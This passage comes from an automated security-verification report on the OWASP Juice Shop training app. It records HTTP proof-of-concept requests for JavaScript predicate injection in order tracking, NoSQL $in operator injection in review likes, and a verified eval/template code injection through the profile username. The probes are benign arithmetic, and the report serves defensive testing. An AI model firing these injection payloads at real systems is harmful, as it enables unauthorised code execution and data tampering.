Compared with the false condition in step 18: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123' && (593026===593834) && '1'=='1" → "nonexistentorder123' && (593026===593026) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593026===593026) && '1'=='1"}]}
```

**Attack · step 18** (false condition) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 16: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123" → "nonexistentorder123' && (593026===593834) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593026===593834) && '1'=='1"}]}
```

**Attack · step 19** (true condition, second form) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593026%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the false condition, second form in step 20: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123' && (593834!==593834) && '1'=='1" → "nonexistentorder123' && (593834!==593026) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593026%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593834!==593026) && '1'=='1"}]}
```

**Attack · step 20** (false condition, second form) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593834%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 16: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123" → "nonexistentorder123' && (593834!==593834) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593834%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593834!==593834) && '1'=='1"}]}
```

**Attack · step 22** (true condition) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the false condition in step 23: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123' && (593026===593834) && '1'=='1" → "nonexistentorder123' && (593026===593026) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593026%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593026===593026) && '1'=='1"}]}
```

**Attack · step 23** (false condition) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 16: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123" → "nonexistentorder123' && (593026===593834) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593026%3D%3D%3D593834%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593026===593834) && '1'=='1"}]}
```

**Attack · step 24** (true condition, second form) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593026%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the false condition, second form in step 25: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123' && (593834!==593834) && '1'=='1" → "nonexistentorder123' && (593834!==593026) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593026%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593834!==593026) && '1'=='1"}]}
```

**Attack · step 25** (false condition, second form) · `GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593834%29%20%26…` as anonymous → 200, 96 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 16: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorder123" → "nonexistentorder123' && (593834!==593834) && '1'=='1".
```

```http
GET /rest/track-order/nonexistentorder123%27%20%26%26%20%28593834%21%3D%3D593834%29%20%26%26%20%271%27%3D%3D%271 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[{"orderId":"nonexistentorder123' && (593834!==593834) && '1'=='1"}]}
```

**Step 3** · `GET /rest/track-order/nonexistentorder123%27` as anonymous → 500, 2564 bytes

```text
engine error: yes
```

```http
GET /rest/track-order/nonexistentorder123%27 HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<html>
  <head>
    <meta charset='utf-8'> 
    <title>⟦SyntaxError⟧: Invalid or unexpected token</title>
    <style>* {
  margin: 0;
  padding: 0;
  outline: 0;
}

body {
  padding: 80px 100px;
[…]
[…] excerpt; full record in HAR
```

**Step 32** · `GET /rest/order-history` as account-1 → 200, 30 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/order-history HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","⟦data⟧":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 18 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 2.
- **Result** — the true and false conditions got the same answer, so the answer does not show the injected condition.
- **Runtime test** — no result. No proof: the test ran, but the true and false conditions got the same answer, so the answer does not show the injected condition.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   nonexistentorder123' && {{predicate}} && '1'=='1
Responses  baseline 200, 63 B; crafted 500 · 200, 920 B · 200, 57 B · 200, 96 B

the agent said: "The id is spliced unsanitized into a $where JS predicate; js_predicate_template proves injection by generating fresh true/false predicates whose controls split responses consistently."

experiment check: the true and false predicates did not separate the observation into two classes; with && the predicates only keep or suppress the record the baseline finds, so the baseline must find one the identity can read, such as an id from a recorded answer; apart from the sent value every answer is the same, the baseline's too, so the baseline matched no stored record that a condition could show or hide (VER-008): use as baseline the identifier of a record a test identity may read, or create the test's own record first  (plain: the true and false conditions got the same answer, so the answer does not show the injected condition)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-fa6014f3cb646d79-poc.har` · [test details](#details-t-034)

<a id="t-091"></a>
#### 🟦 T-091 · NoSQL operator injection in review like — routes/likeProductReviews.ts:35

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-22 22:28 UTC | [F-091](../assessment/appsec-assessment-juice-shop-standard.html#t-091) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: repeat every declared control at least twice using distinct requests; so far baseline 1 of 2, positive 1 of 2, negative 0 of 2, positive_other 0 of 2, negative_other 0 of 2.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 4 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **14** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **17** | `POST /rest/products/reviews` | account-1 | 200, 316 bytes |
| **18** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-091-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 17** (baseline input) · `POST /rest/products/reviews` as account-1 → 200, 316 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrf7d8cdb60","id":⟦"X292BETASx87HeWyA"}⟧

⟦HTTP/1.1 200 OK⟧
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"X292BETASx87HeWyA"}],"updated":[{"message":"One of my⟧ favorites!","author":"admin@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"X292BETASx87HeWyA"}]}
```

**Attack · step 18** (true condition) · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```text
Compared with the normal request in step 17: status 403 instead of 200; 13 of 13 JSON values differ, e.g. /modified: 1 → absent; /original/0/message: "One of my favorites!" → absent.
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrf7d8cdb60","id":⟦{⟧"$in":["X292BETASx87HeWyA"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**Step 14** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrf7d8cdb60","id":⟦"-1"}⟧

⟦HTTP/1.1 404 Not Found⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not found"}⟧
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 8 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 18, where control 'true #1' was refused (HTTP 403).
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: repeat every declared control at least twice using distinct requests; so far baseline 1 of 2, positive 1 of 2, negative 0 of 2, positive_other 0 of 2, negative_other 0 of 2.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 404, 21 B · 200, 316 B; crafted 400 · 404 · 403, 23 B

the agent said: "id as a raw JSON field accepts a Mongo operator object such as {$in:[...]} that matches an existing review's _id (success), while a value that doesn't match any real id fails (not found); this is NoSQL operator injection on the write path."

experiment check: the controls stopped at step 18, where control 'true #1' was refused (HTTP 403)
verdict not accepted: repeat every declared control at least twice using distinct requests; so far baseline 1 of 2, positive 1 of 2, negative 0 of 2, positive_other 0 of 2, negative_other 0 of 2
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-091-poc.har` · [test details](#details-t-091)

<a id="t-090"></a>
#### 🟨 T-090 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-22 22:32 UTC | [F-090](../assessment/appsec-assessment-juice-shop-standard.html#t-090) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | account-1 | 200, 399 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 8 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **13** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **18** | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| **19** | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-090-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 18** (baseline input) · `POST /rest/products/reviews` as account-1 → 200, 476 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfd05a0d3b","id":⟦"Pj3MBAPk369PahbxH"}⟧

⟦HTTP/1.1 200 OK⟧
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":[],"_id":"Pj3MBAPk369PahbxH"}],"updated":[{"message":"Great! We'll have an apple party.⟧ Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":1,"likedBy":["jim@juice-sh.op"],"_id":"Pj3MBAPk369PahbxH"}]}
```

**Attack · step 19** (true condition) · `POST /rest/products/reviews` as account-1 → 403, 23 bytes

```text
Compared with the normal request in step 18: status 403 instead of 200; 13 of 13 JSON values differ, e.g. /modified: 1 → absent; /original/0/message: "Great! We'll have an apple party. Everyone brings an apple  → absent.
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfd05a0d3b","id":⟦{⟧"$in":["Pj3MBAPk369PahbxH"]}}

⟦HTTP/1.1 403 Forbidden⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not allowed"}⟧
```

**Step 13** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrfd05a0d3b","id":⟦"vrfd05a0d3b-nonexistent"}⟧

⟦HTTP/1.1 404 Not Found⟧
content-type: application/json; charset=utf-8

⟦{"error":"Not found"}⟧
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 8 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 19, where control 'true #1' was refused (HTTP 403).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 404, 21 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "req.body.id passed unvalidated into findOne/update filters: baseline using a real review _id should like it (200, nModified=1); $in operator controls containing/excluding that real id should split true/false responses the same way, proving operator injection."

experiment check: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-090-poc.har` · [test details](#details-t-090)

### Code injection

<a id="t-006"></a>
#### 🟥 T-006 · Code execution — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-95 · injection | not-reviewed | 2026-12-22 22:34 UTC | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) | 2 open evidence issues · Evidence review stopped |

**What the test showed:** Eval injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 39, 49: 302; baseline input, read with /profile, steps 40, 50: 200; true condition, steps 41, 45, 51, 55: 302, the same answer; true condition, read with /profile, steps 42, 46, 52, 56: its result returned; false condition, steps 43, 47, 53, 57: 302, the same answer; false condition, read with /profile, steps 44, 48, 54, 58: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5116 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5114 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5116 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5114 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5119 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5117 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1042 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 49, 50, 51, 52, 53, 54, 55, 56, 57, 58.

```text
Test agent's account: An authenticated user set their username to a #{...} expression containing the finding marker plus server-side arithmetic. The profile page then displayed the computed product/sum instead of the literal string, proving the server ran eval() on attacker-controlled input and rendered the result via Pug.
```

**Normal request · step 39** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to plain marker string
```

```http
POST /profile HTTP/1.1

{"username":"vrfec03e72e"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 40** · `GET /profile` as account-1 → 200, 5112 bytes

```text
Test agent: Baseline profile page renders unmodified username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{'vrfec03e72e-'+(6889*3388)} (true branch)
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfec03e72e-'+(6889*3388)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 42** · `GET /profile` as account-1 → 200, 5138 bytes

```text
Test agent: Profile page shows evaluated product 23339932, not the literal expression
Verifier's observation: its result returned
⟦vrfec03e72e-23339932</p>⟧: Server computed 6889*3388 via eval() and rendered it
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrfec03e72e-23339932</p>⟧
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to #{'vrfec03e72e-'+(6889+3388)} (false branch)
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfec03e72e-'+(6889+3388)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5135 bytes

```text
Test agent: Profile page shows evaluated sum 10277, matching the different arithmetic operator
Verifier's observation: its result returned
⟦vrfec03e72e-10277</p>⟧: Server computed 6889+3388 via eval(), confirming code execution not reflection
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrfec03e72e-10277</p>⟧
```

**Control · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat true variant with different operands (6889*3389)
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfec03e72e-'+(6889*3389)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5138 bytes

```text
Test agent: Profile page shows evaluated product 23346821
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

vrfec03e72e-23346821</p>
```

**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat false variant with different operands (6889+3389)
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfec03e72e-'+(6889+3389)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5135 bytes

```text
Test agent: Profile page shows evaluated sum 10278
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

vrfec03e72e-10278</p>
```

**Normal request · step 49** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfec03e72e⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 50** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5112 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 51** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfec03e72e-'⟦+(6889*3388)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5138 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5138 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfec03e72e-⟦23339932⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 53** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfec03e72e-'⟦+(6889+3388)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5135 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5135 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfec03e72e-⟦10277⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfec03e72e-'⟦+(6889*3389)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5138 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5138 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfec03e72e-⟦23346821⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfec03e72e-'⟦+(6889+3389)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5135 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5135 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfec03e72e-⟦10278⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
